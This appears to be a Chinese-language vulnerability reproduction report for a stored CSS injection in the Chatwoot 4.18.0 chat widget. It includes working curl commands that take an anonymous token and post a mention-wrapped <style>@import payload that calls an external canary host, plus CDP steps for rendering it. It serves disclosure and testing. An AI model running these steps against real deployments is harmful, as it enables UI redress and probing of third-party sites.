# Chatwoot 4.18.0 匿名 widget 会话存储型 CSS 注入（mention 内 `<style>@import` 绕过 DOMPurify）

## 结论

Chatwoot 4.x 的 widget 消息渲染链对 mention 标签内的 `<style>` 不做剥离。
持有公开 `website_token` 的匿名会话即可把 CSS 注入写入会话消息，服务端原样入库；
生产 widget 页面渲染后 DOM 中出现活的 `<style>` 元素并真实发起 CSS 外连。

- **成立**：存储型 CSS 注入（入库原样 + 生产 DOM 有活 style 节点 + canary 收到 Referer=目标域 的 CSS 请求）。
- **不成立**：JS 执行。DOMPurify 3.4.13 默认配置剥除 `on*` 事件属性，`<script>` 亦不执行。
- **未证**：跨用户数据读取。侧信道（CSS 属性选择器）为设计级可行，未完成生产复核。

## 前置条件

1. 目标为 Chatwoot 4.x，暴露 `/widget` 与 `/api/v1/widget/*`。
2. 公开 `website_token`：页面上的 `/widget?website_token=<T>` 链接，或前端 chunk 里
   `chatwootSDK.run({websiteToken:"<T>"})`。
3. 任意匿名 widget 会话：`GET /widget?website_token=<T>` 响应正文内
   `window.authToken = '<JWT>'`，每次加载新发，无需注册/登录。
4. 一个 https 可回连的 canary（合法证书）。目标页面是 https，CSS 里的 http 资源会被浏览器拦。

## 复现步骤

变量：`B`=站点根（不带尾斜杠）；`T`=website_token；`T1`=匿名 JWT；`C`=canary 域名。

### 1) 取匿名身份

```bash
curl -s --noproxy '*' "$B/widget?website_token=$T" \
  | grep -o "window.authToken = '[^']*'"
# 得到 T1

curl -s --noproxy '*' "$B/api/v1/widget/contact?website_token=$T" \
  -H "X-Auth-Token: $T1"
# 期望 200 {"id":<contact_id>,"has_email":false,...}
```

### 2) 投递载荷

`<style>` 必须出现在 mention 标签的**可见文本**里，链接目标固定为
`mention://user/1/a`（任意存在的 mention 形式即可）：

```bash
curl -s --noproxy '*' -X POST "$B/api/v1/widget/messages?website_token=$T" \
  -H "X-Auth-Token: $T1" \
  -H 'Content-Type: application/json' \
  -d '{"content":"probe [@<style>@import url(https://'"$C"'/css/<NONCE>);</style>](mention://user/1/a) end"}'
```

期望：`200`，响应 `content` 字段中含 `\u003cstyle\u003e@import url(...)`。
若回包变成 `&lt;style&gt;` 或被整段删除，说明该版本已修。

### 3) 回读确认未被清洗

```bash
curl -s --noproxy '*' "$B/api/v1/widget/messages?website_token=$T" \
  -H "X-Auth-Token: $T1" -o msgs.json
python3 - <<'PY'
import json
d=json.load(open('msgs.json'))
for m in d:
    if m['id']==<MSG_ID>:
        print(repr(m['content']))
PY
```

与提交内容逐字节比对，`<`/`>` 应保持为 `\u003c`/`\u003e` 的原始字符而非实体转义。

### 4) 生产页面渲染验证（决定性一步）

新建的匿名会话默认看不到此前投递的消息，必须把页面自带的 token 覆盖成 `T1`：

```
CDP: Page.addScriptToEvaluateOnNewDocument
     source = "window.authToken='<T1>';"
CDP: Page.navigate "$B/widget?website_token=$T&locale=en"
点击 "Continue conversation"
CDP: Runtime.evaluate "document.documentElement.outerHTML"
```

判据三连：

1. `outerHTML` 中出现活的 `<style>@import url(https://<C>/css/<NONCE>);</style>`；
2. canary 访问日志出现 `GET /css/<NONCE>`；
3. 该请求的 `Referer` 指向目标站点域、UA 为本机浏览器（区别于服务端抓取）。

### 5) 阴性对照（必做）

再投一条纯文本消息，正文里同样包含 canary URL，但不带 `<style>`、不放在 mention 里：

```bash
-d '{"content":"probe CONTROL plaintext https://'"$C"'/css/<NONCE>ctl"}'
```

同法渲染 → canary **不应**收到 `/css/<NONCE>ctl`。
这一组用来排除"页面其它引用导致的出连"，没有它就不能把外连归因于 CSS `@import`。

## 判据汇总

| 检查 | 成立 | 不成立 |
|---|---|---|
| 入库 | content 中 `<style>` 原样保留 | 被实体转义或剥离 |
| 渲染 | DOM 中有活 `<style>` 节点 | 仅有文本 / 被移除 |
| 出连 | canary 收到且 Referer=目标域 | 无请求或 Referer 异常 |
| 归因 | 纯文本对照无请求 | 对照也触发（说明另有来源） |

## 影响与边界

- **能做什么**：UI redress（覆盖/隐藏 widget 界面元素）、基于 CSS 属性选择器的 DOM 属性探测
  （例如 `html[dir=ltr]` / `html[dir=rtl]` 指向不同 `background-image`），以及向外部服务端回连确认。
- **不能做什么**：执行 JS（`on*` 被 DOMPurify 3.4.13 默认配置剥除）；未验证跨用户消息读取。
- **上报口径**：按 Stored CSS Injection / UI redress 上报，不要按 Stored XSS 上报。

## 失败常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 回包含 `&lt;style&gt;` | 该版本已修 mention 渲染侧，换投递点或放弃 |
| 渲染后无出连 | canary 非 https / 证书不受信；或消息不在当前会话 |
| curl 能存、浏览器看不到 | 新 token 看不到旧会话；必须 CDP 覆盖 `window.authToken` |
| 客服端始终不渲染 | 客服不在线（widget 显示 away）；需在工作时段复核，不能据此否定 |
| 想升级成 JS 执行 | 先验证 `on*`：4.18 实测全部被剥，不要臆测 |
